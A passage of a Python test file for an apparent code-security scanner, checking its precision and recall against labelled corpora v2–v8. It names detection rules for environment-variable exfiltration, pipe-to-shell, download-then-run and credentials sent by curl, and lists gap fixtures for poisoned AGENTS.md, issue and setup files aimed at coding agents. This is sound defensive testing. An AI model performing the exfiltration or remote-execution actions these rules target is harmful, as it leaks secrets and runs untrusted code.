        self.assertNotIn("X" * 32, json.dumps(result))

    def test_shipped_corpus_v2_evaluates_clean(self):
        result = bg.evaluate_corpus(self.shipped_corpus_v2())
        self.assertEqual(result["schema"], "bastionglass.corpus-evaluation.v1")
        self.assertEqual(result["corpus_version"], "2")
        self.assertEqual(result["entries_evaluated"], 27)
        # v2's labels predate G25, and one of them is the scope limit G25
        # closes: n11 documents download-then-run as a negative for the
        # G9 direct-pipe rule, so against the current rule set it is the
        # single expected mismatch — the frozen manifest is untouched;
        # corpus v7 (G26) re-measures with revised fixtures.
        self.assertEqual(len(result["mismatches"]), 1)
        self.assertEqual(result["mismatches"][0]["id"], "n11-download-then-run")
        self.assertEqual(result["mismatches"][0]["expected"], [])
        self.assertEqual(result["mismatches"][0]["actual"],
                         ["code.split_download_and_execute_candidate"])
        self.assertEqual(result["overall"]["true_positives"], 11)
        self.assertEqual(result["overall"]["false_positives"], 1)
        self.assertEqual(result["overall"]["false_negatives"], 0)
        self.assertEqual(result["overall"]["precision"], 11 / 12)
        self.assertEqual(result["overall"]["recall"], 1.0)
        # Every rule except the G13 env-exfiltration rule, the G16
        # encoded-payload rule, the G21 credential-in-data rule, the
        # G23 credential-in-header-or-URL rule and the G27
        # credential-in-other-header rule has fixtures: the G9
        # pipe-to-shell rule's per-rule rates are defined in v2 (they were
        # null in v1); the G13 rule's rates stay null here until corpus
        # v3 (G14), the G16 rule's rates stay null until corpus v4 (G17),
        # the G21 rule's rates stay null until corpus v5 (G22), the G23
        # rule's rates are defined in corpus v6 (G24), the G27 rule's
        # rates are defined in corpus v8 (G28) and the G29 rule's rates
        # are defined in corpus v9 (G30). The G25 rule
        # has no fixture in v2 — its single firing is the n11 mismatch
        # above (FP 1, precision 0.0, recall undefined).
        # The G41 rule has no fixture in v2 — its rates are defined
        # in corpus v13 (G42).
        for rule_id, metrics in result["per_rule"].items():
            with self.subTest(rule=rule_id):
                if rule_id in ("code.env_exfiltration_candidate",
                               "code.encoded_payload_to_shell_candidate",
                               "code.credential_in_network_data_candidate",
                               "code.credential_in_header_or_url_candidate",
                               "code.credential_in_other_header_candidate",
                               "code.split_download_and_execute_remote_name_candidate",
                               "code.archive_extract_and_execute_candidate"):
                    self.assertIsNone(metrics["precision"])
                    self.assertIsNone(metrics["recall"])
                    continue
                if rule_id == "code.split_download_and_execute_candidate":
                    self.assertEqual(metrics["true_positives"], 0)
                    self.assertEqual(metrics["false_positives"], 1)
                    self.assertEqual(metrics["false_negatives"], 0)
                    self.assertEqual(metrics["precision"], 0.0)
                    self.assertIsNone(metrics["recall"])
                    continue
                self.assertEqual(metrics["precision"], 1.0)
                self.assertEqual(metrics["recall"], 1.0)
        pipe = result["per_rule"]["code.remote_pipe_to_shell_candidate"]
        self.assertEqual(pipe["true_positives"], 2)
        self.assertEqual(pipe["false_positives"], 0)
        self.assertEqual(pipe["false_negatives"], 0)
        self.assertEqual([gap["id"] for gap in result["known_gaps"]],
                         ["x01-poisoned-agents-md", "x02-poisoned-issue", "x03-poisoned-setup"])
        # The x03 note is revised in v2: pipe-to-shell is covered now, curl
        # exfiltration remains the recorded gap.
        x03 = [gap for gap in result["known_gaps"] if gap["id"] == "x03-poisoned-setup"][0]
        self.assertIn("pipe-to-shell half is now covered", x03["note"])
        self.assertIn("curl exfiltration", x03["note"])
        self.assertIn("not production efficacy", result["corpus_limits"])
        self.assertEqual(result["security_verdict"], "not_provided")
        self.assertNotIn("X" * 32, json.dumps(result))

    def test_corpus_v2_schema_accepted(self):
        path = self.write_corpus(
            [self.entry("ok", "safe.py", "negative", [], "rules")],
            {"safe.py": "print('synthetic')\n"},
            schema="bastionglass.corpus.v2", version="2")
        result = bg.evaluate_corpus(path)
        self.assertEqual(result["corpus_version"], "2")
        self.assertEqual(result["mismatches"], [])

    def test_shipped_corpus_v3_evaluates_clean(self):
        result = bg.evaluate_corpus(self.shipped_corpus_v3())
        self.assertEqual(result["schema"], "bastionglass.corpus-evaluation.v1")
        self.assertEqual(result["corpus_version"], "3")
        self.assertEqual(result["entries_evaluated"], 37)
        # v3's labels predate G25, and one of them is the scope limit G25
        # closes: n11 documents download-then-run as a negative for the
        # G9 direct-pipe rule, so against the current rule set it is the
        # single expected mismatch — the frozen manifest is untouched;
        # corpus v7 (G26) re-measures with revised fixtures.
        self.assertEqual(len(result["mismatches"]), 1)
        self.assertEqual(result["mismatches"][0]["id"], "n11-download-then-run")
        self.assertEqual(result["mismatches"][0]["expected"], [])
        self.assertEqual(result["mismatches"][0]["actual"],
                         ["code.split_download_and_execute_candidate"])
        self.assertEqual(result["overall"]["true_positives"], 16)
        self.assertEqual(result["overall"]["false_positives"], 1)
        self.assertEqual(result["overall"]["false_negatives"], 0)
        self.assertEqual(result["overall"]["precision"], 16 / 17)
        self.assertEqual(result["overall"]["recall"], 1.0)
        # Every rule except the G16 encoded-payload rule, the G21
        # credential-in-data rule, the G23 credential-in-header-or-URL
        # rule and the G27 credential-in-other-header rule has fixtures
        # in v3: the G13 env-exfiltration rule's per-rule rates are
        # defined here (they were null in v1 and v2); the G16 rule's
        # rates stay null until corpus v4 (G17), the G21 rule's rates
        # stay null until corpus v5 (G22), the G23 rule's rates are
        # defined in corpus v6 (G24) and the G27 rule's rates are defined
        # in corpus v8 (G28). The G25 rule has no fixture in v3 — its
        # single firing is the n11 mismatch above (FP 1, precision 0.0,
        # recall undefined).
        # The G41 rule has no fixture in v3 — its rates are defined
        # in corpus v13 (G42).
        for rule_id, metrics in result["per_rule"].items():
            with self.subTest(rule=rule_id):
                if rule_id in ("code.encoded_payload_to_shell_candidate",
                               "code.credential_in_network_data_candidate",
                               "code.credential_in_header_or_url_candidate",
                               "code.credential_in_other_header_candidate",
                               "code.split_download_and_execute_remote_name_candidate",
                               "code.archive_extract_and_execute_candidate"):
                    self.assertIsNone(metrics["precision"])
                    self.assertIsNone(metrics["recall"])
                    continue
                if rule_id == "code.split_download_and_execute_candidate":
                    self.assertEqual(metrics["true_positives"], 0)
                    self.assertEqual(metrics["false_positives"], 1)
                    self.assertEqual(metrics["false_negatives"], 0)
                    self.assertEqual(metrics["precision"], 0.0)
                    self.assertIsNone(metrics["recall"])
                    continue
                self.assertEqual(metrics["precision"], 1.0)
                self.assertEqual(metrics["recall"], 1.0)
        env = result["per_rule"]["code.env_exfiltration_candidate"]
        self.assertEqual(env["true_positives"], 5)
        self.assertEqual(env["false_positives"], 0)
        self.assertEqual(env["false_negatives"], 0)
        self.assertEqual([gap["id"] for gap in result["known_gaps"]],
                         ["x01-poisoned-agents-md", "x02-poisoned-issue", "x03-poisoned-setup"])
        # The x03 note is revised in v3: pipe-to-shell and env-dump are
        # covered now; a literal token in curl -d remains the recorded gap.
        x03 = [gap for gap in result["known_gaps"] if gap["id"] == "x03-poisoned-setup"][0]
        self.assertIn("env-dump half is now covered", x03["note"])
        self.assertIn("literal token", x03["note"])
        self.assertIn("not production efficacy", result["corpus_limits"])
        self.assertEqual(result["security_verdict"], "not_provided")
        self.assertNotIn("X" * 32, json.dumps(result))

    def test_shipped_corpus_v4_evaluates_clean(self):
        result = bg.evaluate_corpus(self.shipped_corpus_v4())
        self.assertEqual(result["schema"], "bastionglass.corpus-evaluation.v1")
        self.assertEqual(result["corpus_version"], "4")
        self.assertEqual(result["entries_evaluated"], 47)
        # v4's labels predate G25, and one of them is the scope limit G25
        # closes: n11 documents download-then-run as a negative for the
        # G9 direct-pipe rule, so against the current rule set it is the
        # single expected mismatch — the frozen manifest is untouched;
        # corpus v7 (G26) re-measures with revised fixtures.
        self.assertEqual(len(result["mismatches"]), 1)
        self.assertEqual(result["mismatches"][0]["id"], "n11-download-then-run")
        self.assertEqual(result["mismatches"][0]["expected"], [])
        self.assertEqual(result["mismatches"][0]["actual"],
                         ["code.split_download_and_execute_candidate"])
        self.assertEqual(result["overall"]["true_positives"], 21)
        self.assertEqual(result["overall"]["false_positives"], 1)
        self.assertEqual(result["overall"]["false_negatives"], 0)
        self.assertEqual(result["overall"]["precision"], 21 / 22)
        self.assertEqual(result["overall"]["recall"], 1.0)
        # Ten of the thirteen rules have fixtures in v4: the G16
        # encoded-payload rule's per-rule rates are defined here (they
        # were null in v1, v2 and v3); the G21 credential-in-data rule's
        # rates are defined in corpus v5 (G22), the G23
        # credential-in-header-or-URL rule's rates are defined in
        # corpus v6 (G24) and the G27 credential-in-other-header rule's
        # rates are defined in corpus v8 (G28). The G25 rule has no
        # fixture in v4 — its single firing is the n11 mismatch above
        # (FP 1, precision 0.0, recall undefined).
        # The G41 rule has no fixture in v4 — its rates are defined
        # in corpus v13 (G42).
        for rule_id, metrics in result["per_rule"].items():
            with self.subTest(rule=rule_id):
                if rule_id in ("code.credential_in_network_data_candidate",
                               "code.credential_in_header_or_url_candidate",
                               "code.credential_in_other_header_candidate",
                               "code.split_download_and_execute_remote_name_candidate",
                               "code.archive_extract_and_execute_candidate"):
                    self.assertIsNone(metrics["precision"])
                    self.assertIsNone(metrics["recall"])
                    continue
                if rule_id == "code.split_download_and_execute_candidate":
                    self.assertEqual(metrics["true_positives"], 0)
                    self.assertEqual(metrics["false_positives"], 1)
                    self.assertEqual(metrics["false_negatives"], 0)
                    self.assertEqual(metrics["precision"], 0.0)
                    self.assertIsNone(metrics["recall"])
                    continue
                self.assertEqual(metrics["precision"], 1.0)
                self.assertEqual(metrics["recall"], 1.0)
        encoded = result["per_rule"]["code.encoded_payload_to_shell_candidate"]
        self.assertEqual(encoded["true_positives"], 5)
        self.assertEqual(encoded["false_positives"], 0)
        self.assertEqual(encoded["false_negatives"], 0)
        self.assertEqual([gap["id"] for gap in result["known_gaps"]],
                         ["x01-poisoned-agents-md", "x02-poisoned-issue", "x03-poisoned-setup"])
        # The x03 note is unchanged in v4: pipe-to-shell and env-dump are
        # covered; a literal token in curl -d remains the recorded gap.
        x03 = [gap for gap in result["known_gaps"] if gap["id"] == "x03-poisoned-setup"][0]
        self.assertIn("env-dump half is now covered", x03["note"])
        self.assertIn("literal token", x03["note"])
        self.assertIn("not production efficacy", result["corpus_limits"])
        self.assertEqual(result["security_verdict"], "not_provided")
        self.assertNotIn("X" * 32, json.dumps(result))

    def test_corpus_v4_schema_accepted(self):
        path = self.write_corpus(
            [self.entry("ok", "safe.py", "negative", [], "rules")],
            {"safe.py": "print('synthetic')\n"},
            schema="bastionglass.corpus.v4", version="4")
        result = bg.evaluate_corpus(path)
        self.assertEqual(result["corpus_version"], "4")
        self.assertEqual(result["mismatches"], [])

    def test_shipped_corpus_v5_evaluates_clean(self):
        result = bg.evaluate_corpus(self.shipped_corpus_v5())
        self.assertEqual(result["schema"], "bastionglass.corpus-evaluation.v1")
        self.assertEqual(result["corpus_version"], "5")
        self.assertEqual(result["entries_evaluated"], 57)
        # v5's labels predate G23 and G25, and two of them are scope
        # limits those rules close: n25 documents a literal token in an
        # Authorization header as a negative for the G21 data-only rule,
        # and n11 documents download-then-run as a negative for the G9
        # direct-pipe rule, so against the current rule set they are the
        # two expected mismatches — the frozen manifest is untouched;
        # corpus v6 (G24) re-measures n25 with revised fixtures, and
        # corpus v7 (G26) re-measures n11 the same way.
        self.assertEqual(len(result["mismatches"]), 2)
        self.assertEqual(result["mismatches"][0]["id"], "n11-download-then-run")
        self.assertEqual(result["mismatches"][0]["expected"], [])
        self.assertEqual(result["mismatches"][0]["actual"],
                         ["code.split_download_and_execute_candidate"])
        self.assertEqual(result["mismatches"][1]["id"], "n25-curl-header-token")
        self.assertEqual(result["mismatches"][1]["expected"], [])
        self.assertEqual(result["mismatches"][1]["actual"],
                         ["code.credential_in_header_or_url_candidate"])
        self.assertEqual(result["overall"]["true_positives"], 27)
        self.assertEqual(result["overall"]["false_positives"], 2)
        self.assertEqual(result["overall"]["false_negatives"], 0)
        self.assertEqual(result["overall"]["precision"], 27 / 29)
        self.assertEqual(result["overall"]["recall"], 1.0)
        # All ten rules with fixtures in v5 have defined rates (the G21
        # credential-in-data rule's were null in v1, v2, v3 and v4); the
        # G23 rule has no fixture in v5 — its single firing is the n25
        # mismatch above (FP 1, precision 0.0, recall undefined) — and
        # the G25 rule has no fixture in v5 either — its single firing is
        # the n11 mismatch above (FP 1, precision 0.0, recall undefined).
        # The G27 rule has no fixture in v5 either, so its per-rule rates
        # are undefined here; they are defined in corpus v8 (G28).
        # The G41 rule has no fixture in v5 — its rates are defined
        # in corpus v13 (G42).
        for rule_id, metrics in result["per_rule"].items():
            with self.subTest(rule=rule_id):
                if rule_id == "code.credential_in_header_or_url_candidate":
                    self.assertEqual(metrics["true_positives"], 0)
                    self.assertEqual(metrics["false_positives"], 1)
                    self.assertEqual(metrics["false_negatives"], 0)
                    self.assertEqual(metrics["precision"], 0.0)
                    self.assertIsNone(metrics["recall"])
                    continue
                if rule_id == "code.split_download_and_execute_candidate":
                    self.assertEqual(metrics["true_positives"], 0)
                    self.assertEqual(metrics["false_positives"], 1)
                    self.assertEqual(metrics["false_negatives"], 0)
                    self.assertEqual(metrics["precision"], 0.0)
                    self.assertIsNone(metrics["recall"])
                    continue
                if rule_id == "code.credential_in_other_header_candidate":
                    # No fixture exercises the G27 rule in v5, so its
                    # per-rule rates are undefined here; they are defined
                    # in corpus v8 (G28).
                    self.assertIsNone(metrics["precision"])
                    self.assertIsNone(metrics["recall"])
                    continue
                if rule_id == "code.split_download_and_execute_remote_name_candidate":
                    # No fixture exercises the G29 rule in v5, so its
                    # per-rule rates are undefined here; they are defined
                    # in corpus v9 (G30).
                    self.assertIsNone(metrics["precision"])
                    self.assertIsNone(metrics["recall"])
                    continue
                if rule_id == "code.archive_extract_and_execute_candidate":
                    # No fixture exercises the G41 rule in this corpus
                    # version, so its per-rule rates are undefined
                    # here; they are defined in corpus v13 (G42).
                    self.assertIsNone(metrics["precision"])
                    self.assertIsNone(metrics["recall"])
                    continue
                self.assertEqual(metrics["precision"], 1.0)
                self.assertEqual(metrics["recall"], 1.0)
        credential = result["per_rule"]["code.credential_in_network_data_candidate"]
        self.assertEqual(credential["true_positives"], 5)
        self.assertEqual(credential["false_positives"], 0)
        self.assertEqual(credential["false_negatives"], 0)
        self.assertEqual([gap["id"] for gap in result["known_gaps"]],
                         ["x01-poisoned-agents-md", "x02-poisoned-issue", "x03-poisoned-setup"])
        # The x03 note is revised in v5: all three halves of the attack
        # now have a rule; the fixture itself still fires zero rules
        # because its token is a short placeholder below the G21 shapes.
        x03 = [gap for gap in result["known_gaps"] if gap["id"] == "x03-poisoned-setup"][0]
        self.assertIn("literal-token-in-curl-d half", x03["note"])
        self.assertIn("now have a rule", x03["note"])
        self.assertIn("not production efficacy", result["corpus_limits"])
        self.assertEqual(result["security_verdict"], "not_provided")
        self.assertNotIn("X" * 32, json.dumps(result))

    def test_corpus_v5_schema_accepted(self):
        path = self.write_corpus(
            [self.entry("ok", "safe.py", "negative", [], "rules")],
            {"safe.py": "print('synthetic')\n"},
            schema="bastionglass.corpus.v5", version="5")
        result = bg.evaluate_corpus(path)
        self.assertEqual(result["corpus_version"], "5")
        self.assertEqual(result["mismatches"], [])

    def test_shipped_corpus_v6_evaluates_clean(self):
        result = bg.evaluate_corpus(self.shipped_corpus_v6())
        self.assertEqual(result["schema"], "bastionglass.corpus-evaluation.v1")
        self.assertEqual(result["corpus_version"], "6")
        self.assertEqual(result["entries_evaluated"], 67)
        # v6's labels predate G25 and G27, and two of them are scope
        # limits those rules close: n11 documents download-then-run as a
        # negative for the G9 direct-pipe rule, and n29 documents a token
        # under an X-Api-Key header as a negative for the G23
        # Authorization/Cookie-only rule, so against the current rule set
        # they are the two expected mismatches — the frozen manifest is
        # untouched; corpus v7 (G26) re-measures n11 with revised
        # fixtures, and corpus v8 (G28) re-measured n29 the same way.
        self.assertEqual(len(result["mismatches"]), 2)
        self.assertEqual(result["mismatches"][0]["id"], "n11-download-then-run")
        self.assertEqual(result["mismatches"][0]["expected"], [])
        self.assertEqual(result["mismatches"][0]["actual"],
                         ["code.split_download_and_execute_candidate"])
        self.assertEqual(result["mismatches"][1]["id"], "n29-curl-header-x-api-key")
        self.assertEqual(result["mismatches"][1]["expected"], [])
        self.assertEqual(result["mismatches"][1]["actual"],
                         ["code.credential_in_other_header_candidate"])
        self.assertEqual(result["overall"]["true_positives"], 34)
        self.assertEqual(result["overall"]["false_positives"], 2)
        self.assertEqual(result["overall"]["false_negatives"], 0)
        self.assertEqual(result["overall"]["precision"], 34 / 36)
        self.assertEqual(result["overall"]["recall"], 1.0)
        # All eleven rules with fixtures in v6 have defined per-rule rates
        # here (the G23 credential-in-header-or-URL rule's were null in
        # v1, v2, v3, v4 and v5); the G23 rule fires on p25-p29 plus the
        # revised n25 label (TP 6), and the G21 rule fires on p20-p24
        # plus n30 (TP 6). The G25 rule has no fixture in v6 — its single
        # firing is the n11 mismatch above (FP 1, precision 0.0, recall
        # undefined) — and the G27 rule has no fixture in v6 either —
        # its single firing is the n29 mismatch above (FP 1, precision
        # 0.0, recall undefined).
        # The G41 rule has no fixture in v6 — its rates are defined
        # in corpus v13 (G42).
        for rule_id, metrics in result["per_rule"].items():
            with self.subTest(rule=rule_id):
                if rule_id == "code.split_download_and_execute_candidate":
                    self.assertEqual(metrics["true_positives"], 0)
                    self.assertEqual(metrics["false_positives"], 1)
                    self.assertEqual(metrics["false_negatives"], 0)
                    self.assertEqual(metrics["precision"], 0.0)
                    self.assertIsNone(metrics["recall"])
                    continue
                if rule_id == "code.credential_in_other_header_candidate":
                    self.assertEqual(metrics["true_positives"], 0)
                    self.assertEqual(metrics["false_positives"], 1)
                    self.assertEqual(metrics["false_negatives"], 0)
                    self.assertEqual(metrics["precision"], 0.0)
                    self.assertIsNone(metrics["recall"])
                    continue
                if rule_id == "code.split_download_and_execute_remote_name_candidate":
                    # No fixture exercises the G29 rule in v6, so its
                    # per-rule rates are undefined here; they are defined
                    # in corpus v9 (G30).
                    self.assertIsNone(metrics["precision"])
                    self.assertIsNone(metrics["recall"])
                    continue
                if rule_id == "code.archive_extract_and_execute_candidate":
                    # No fixture exercises the G41 rule in this corpus
                    # version, so its per-rule rates are undefined
                    # here; they are defined in corpus v13 (G42).
                    self.assertIsNone(metrics["precision"])
                    self.assertIsNone(metrics["recall"])
                    continue
                self.assertEqual(metrics["precision"], 1.0)
                self.assertEqual(metrics["recall"], 1.0)
        header = result["per_rule"]["code.credential_in_header_or_url_candidate"]
        self.assertEqual(header["true_positives"], 6)
        self.assertEqual(header["false_positives"], 0)
        self.assertEqual(header["false_negatives"], 0)
        credential = result["per_rule"]["code.credential_in_network_data_candidate"]
        self.assertEqual(credential["true_positives"], 6)
        self.assertEqual(credential["false_positives"], 0)
        self.assertEqual(credential["false_negatives"], 0)
        self.assertEqual([gap["id"] for gap in result["known_gaps"]],
                         ["x01-poisoned-agents-md", "x02-poisoned-issue", "x03-poisoned-setup"])
        # The x03 note is unchanged from v5: all three halves of the attack
        # now have a rule; the fixture itself still fires zero rules
        # because its token is a short placeholder below the G21 shapes.
        x03 = [gap for gap in result["known_gaps"] if gap["id"] == "x03-poisoned-setup"][0]
        self.assertIn("literal-token-in-curl-d half", x03["note"])
        self.assertIn("now have a rule", x03["note"])
        self.assertIn("not production efficacy", result["corpus_limits"])
        self.assertEqual(result["security_verdict"], "not_provided")
        self.assertNotIn("X" * 32, json.dumps(result))
        # The n25 label is revised in v6: the fixture now fires the G23
        # rule, so its manifest entry expects that firing.
        manifest = json.loads((Path(bg.__file__).parent / "corpus" / "v6" / "manifest.json").read_text(encoding="utf-8"))
        n25 = [entry for entry in manifest["entries"] if entry["id"] == "n25-curl-header-token"][0]
        self.assertEqual(n25["expected_rules"], ["code.credential_in_header_or_url_candidate"])
        self.assertIn("predates G23", n25["note"])

    def test_shipped_corpus_v7_evaluates_clean(self):
        result = bg.evaluate_corpus(self.shipped_corpus_v7())
        self.assertEqual(result["schema"], "bastionglass.corpus-evaluation.v1")
        self.assertEqual(result["corpus_version"], "7")
        self.assertEqual(result["entries_evaluated"], 77)
        # v7's labels predate G27 and G29, and two of them are scope
        # limits those rules close: n29 documents a token under an
        # X-Api-Key header as a negative for the G23
        # Authorization/Cookie-only rule, and n35 documents a curl -O
        # remote-name download-then-run as a negative for the G25
        # explicit-output rule, so against the current rule set they are
        # the two expected mismatches — the frozen manifest is untouched;
        # corpus v8 (G28) re-measured n29 with revised fixtures, and
        # corpus v9 (G30) re-measured n35 the same way.
        self.assertEqual(len(result["mismatches"]), 2)
        self.assertEqual(result["mismatches"][0]["id"], "n29-curl-header-x-api-key")
        self.assertEqual(result["mismatches"][0]["expected"], [])
        self.assertEqual(result["mismatches"][0]["actual"],
                         ["code.credential_in_other_header_candidate"])
        self.assertEqual(result["mismatches"][1]["id"], "n35-curl-remote-name-form")
        self.assertEqual(result["mismatches"][1]["expected"], [])
        self.assertEqual(result["mismatches"][1]["actual"],
                         ["code.split_download_and_execute_remote_name_candidate"])
        self.assertEqual(result["overall"]["true_positives"], 40)
        self.assertEqual(result["overall"]["false_positives"], 2)
        self.assertEqual(result["overall"]["false_negatives"], 0)
        self.assertEqual(result["overall"]["precision"], 40 / 42)
        self.assertEqual(result["overall"]["recall"], 1.0)
        # Twelve rules have defined per-rule rates here (the G25
        # split-download-and-execute rule's were null in v1, v2, v3, v4,
        # v5 and v6); the G25 rule fires on p30-p34 plus the revised n11
        # label (TP 6), the G23 rule fires on p25-p29 plus n25 (TP 6),
        # and the G21 rule fires on p20-p24 plus n30 (TP 6). The G27
        # rule has no fixture in v7 — its single firing is the n29
        # mismatch above (FP 1, precision 0.0, recall undefined) — and
        # the G29 rule has no fixture in v7 either — its single firing
        # is the n35 mismatch above (FP 1, precision 0.0, recall
        # undefined).
        # The G41 rule has no fixture in v7 — its rates are defined
        # in corpus v13 (G42).
        for rule_id, metrics in result["per_rule"].items():
            with self.subTest(rule=rule_id):
                if rule_id == "code.credential_in_other_header_candidate":
                    self.assertEqual(metrics["true_positives"], 0)
                    self.assertEqual(metrics["false_positives"], 1)
                    self.assertEqual(metrics["false_negatives"], 0)
                    self.assertEqual(metrics["precision"], 0.0)
                    self.assertIsNone(metrics["recall"])
                    continue
                if rule_id == "code.split_download_and_execute_remote_name_candidate":
                    self.assertEqual(metrics["true_positives"], 0)
                    self.assertEqual(metrics["false_positives"], 1)
                    self.assertEqual(metrics["false_negatives"], 0)
                    self.assertEqual(metrics["precision"], 0.0)
                    self.assertIsNone(metrics["recall"])
                    continue
                if rule_id == "code.archive_extract_and_execute_candidate":
                    # No fixture exercises the G41 rule in this corpus
                    # version, so its per-rule rates are undefined
                    # here; they are defined in corpus v13 (G42).
                    self.assertIsNone(metrics["precision"])
                    self.assertIsNone(metrics["recall"])
                    continue
                self.assertEqual(metrics["precision"], 1.0)
                self.assertEqual(metrics["recall"], 1.0)
        split = result["per_rule"]["code.split_download_and_execute_candidate"]
        self.assertEqual(split["true_positives"], 6)
        self.assertEqual(split["false_positives"], 0)
        self.assertEqual(split["false_negatives"], 0)
        header = result["per_rule"]["code.credential_in_header_or_url_candidate"]
        self.assertEqual(header["true_positives"], 6)
        self.assertEqual(header["false_positives"], 0)
        self.assertEqual(header["false_negatives"], 0)
        credential = result["per_rule"]["code.credential_in_network_data_candidate"]
        self.assertEqual(credential["true_positives"], 6)
        self.assertEqual(credential["false_positives"], 0)
        self.assertEqual(credential["false_negatives"], 0)
        self.assertEqual([gap["id"] for gap in result["known_gaps"]],
                         ["x01-poisoned-agents-md", "x02-poisoned-issue", "x03-poisoned-setup"])
        # The x03 note is unchanged from v6: all three halves of the attack
        # now have a rule; the fixture itself still fires zero rules
        # because its token is a short placeholder below the G21 shapes.
        x03 = [gap for gap in result["known_gaps"] if gap["id"] == "x03-poisoned-setup"][0]
        self.assertIn("literal-token-in-curl-d half", x03["note"])
        self.assertIn("now have a rule", x03["note"])
        self.assertIn("not production efficacy", result["corpus_limits"])
        self.assertEqual(result["security_verdict"], "not_provided")
        self.assertNotIn("X" * 32, json.dumps(result))
        # The n11 label is revised in v7: the fixture now fires the G25
        # rule, so its manifest entry expects that firing.
        manifest = json.loads((Path(bg.__file__).parent / "corpus" / "v7" / "manifest.json").read_text(encoding="utf-8"))
        n11 = [entry for entry in manifest["entries"] if entry["id"] == "n11-download-then-run"][0]
        self.assertEqual(n11["expected_rules"], ["code.split_download_and_execute_candidate"])
        self.assertIn("predates G25", n11["note"])

    def test_shipped_corpus_v8_evaluates_clean(self):
        result = bg.evaluate_corpus(self.shipped_corpus_v8())
        self.assertEqual(result["schema"], "bastionglass.corpus-evaluation.v1")
        self.assertEqual(result["corpus_version"], "8")
        self.assertEqual(result["entries_evaluated"], 87)
        # v8's labels predate G29 and G31, and two of them are scope
        # limits those runs close: n35 documents a curl -O remote-name
        # download-then-run as a negative for the G25 explicit-output
        # rule, and n40 documents a token under a lowercase
        # authorization: header as a negative for both header rules, so
        # against the current rule set they are the two expected
        # mismatches — the frozen manifest is untouched; corpus v9
        # (G30) re-measured n35 with revised fixtures, and corpus v10
        # (G32) re-measures n40 the same way.
        self.assertEqual(len(result["mismatches"]), 2)
        self.assertEqual(result["mismatches"][0]["id"], "n35-curl-remote-name-form")
        self.assertEqual(result["mismatches"][0]["expected"], [])
        self.assertEqual(result["mismatches"][0]["actual"],
                         ["code.split_download_and_execute_remote_name_candidate"])
        self.assertEqual(result["mismatches"][1]["id"], "n40-curl-header-lowercase-authorization")
        self.assertEqual(result["mismatches"][1]["expected"], [])
        self.assertEqual(result["mismatches"][1]["actual"],
                         ["code.credential_in_header_or_url_candidate"])
        self.assertEqual(result["overall"]["true_positives"], 49)
        self.assertEqual(result["overall"]["false_positives"], 2)
        self.assertEqual(result["overall"]["false_negatives"], 0)
        self.assertEqual(result["overall"]["precision"], 49 / 51)
        self.assertEqual(result["overall"]["recall"], 1.0)
        # Thirteen rules have defined per-rule rates here (the G27
        # credential-in-other-header rule's were null in v1, v2, v3, v4,
        # v5, v6 and v7); the G27 rule fires on p35-p39 plus the revised
        # n29 label (TP 6), the G23 rule fires on p25-p29 plus n25 and
        # n39 (TP 7) plus the n40 mismatch (FP 1, precision 7/8), the
        # G21 rule fires on p20-p24 plus n30 and n41 (TP 7), and the
        # private-key rule fires on p01, p24 and p39 (TP 3). The G25
        # rule still fires on p30-p34 plus n11 (TP 6).
        # The G29 rule has no fixture in v8 — its single firing is the
        # n35 mismatch above (FP 1, precision 0.0, recall undefined);
        # its per-rule rates are defined in corpus v9 (G30).
        # The G41 rule has no fixture in v8 — its rates are defined
        # in corpus v13 (G42).
        for rule_id, metrics in result["per_rule"].items():
            with self.subTest(rule=rule_id):
                if rule_id == "code.split_download_and_execute_remote_name_candidate":
                    self.assertEqual(metrics["true_positives"], 0)
                    self.assertEqual(metrics["false_positives"], 1)
                    self.assertEqual(metrics["false_negatives"], 0)
                    self.assertEqual(metrics["precision"], 0.0)
                    self.assertIsNone(metrics["recall"])
                    continue
                if rule_id == "code.credential_in_header_or_url_candidate":
                    self.assertEqual(metrics["true_positives"], 7)
                    self.assertEqual(metrics["false_positives"], 1)
                    self.assertEqual(metrics["false_negatives"], 0)
                    self.assertEqual(metrics["precision"], 7 / 8)
                    self.assertEqual(metrics["recall"], 1.0)
                    continue
                if rule_id == "code.archive_extract_and_execute_candidate":
                    # No fixture exercises the G41 rule in this corpus
                    # version, so its per-rule rates are undefined
                    # here; they are defined in corpus v13 (G42).
                    self.assertIsNone(metrics["precision"])
                    self.assertIsNone(metrics["recall"])
                    continue
                self.assertEqual(metrics["precision"], 1.0)
                self.assertEqual(metrics["recall"], 1.0)
        other = result["per_rule"]["code.credential_in_other_header_candidate"]
        self.assertEqual(other["true_positives"], 6)
        self.assertEqual(other["false_positives"], 0)
        self.assertEqual(other["false_negatives"], 0)
        header = result["per_rule"]["code.credential_in_header_or_url_candidate"]
        self.assertEqual(header["true_positives"], 7)
        self.assertEqual(header["false_positives"], 1)
        self.assertEqual(header["false_negatives"], 0)
        self.assertEqual(header["precision"], 7 / 8)
        self.assertEqual(header["recall"], 1.0)
        credential = result["per_rule"]["code.credential_in_network_data_candidate"]
        self.assertEqual(credential["true_positives"], 7)
        self.assertEqual(credential["false_positives"], 0)
        self.assertEqual(credential["false_negatives"], 0)
        private = result["per_rule"]["secret.private_key_marker"]
        self.assertEqual(private["true_positives"], 3)
        self.assertEqual(private["false_positives"], 0)
        self.assertEqual(private["false_negatives"], 0)
        split = result["per_rule"]["code.split_download_and_execute_candidate"]
        self.assertEqual(split["true_positives"], 6)
        self.assertEqual(split["false_positives"], 0)
        self.assertEqual(split["false_negatives"], 0)
        self.assertEqual([gap["id"] for gap in result["known_gaps"]],
                         ["x01-poisoned-agents-md", "x02-poisoned-issue", "x03-poisoned-setup"])
        # The x03 note is unchanged from v7: all three halves of the attack
        # now have a rule; the fixture itself still fires zero rules
        # because its token is a short placeholder below the G21 shapes.
        x03 = [gap for gap in result["known_gaps"] if gap["id"] == "x03-poisoned-setup"][0]
        self.assertIn("literal-token-in-curl-d half", x03["note"])
        self.assertIn("now have a rule", x03["note"])
        self.assertIn("not production efficacy", result["corpus_limits"])
        self.assertEqual(result["security_verdict"], "not_provided")
        self.assertNotIn("X" * 32, json.dumps(result))
        # The n29 label is revised in v8: the fixture now fires the G27
        # rule, so its manifest entry expects that firing; n39 and n41
        # are cross-rule negatives whose labels say which rule they fire.
        manifest = json.loads((Path(bg.__file__).parent / "corpus" / "v8" / "manifest.json").read_text(encoding="utf-8"))
        n29 = [entry for entry in manifest["entries"] if entry["id"] == "n29-curl-header-x-api-key"][0]
        self.assertEqual(n29["expected_rules"], ["code.credential_in_other_header_candidate"])
        self.assertIn("predates G27", n29["note"])
        n39 = [entry for entry in manifest["entries"] if entry["id"] == "n39-curl-header-authorization-token"][0]
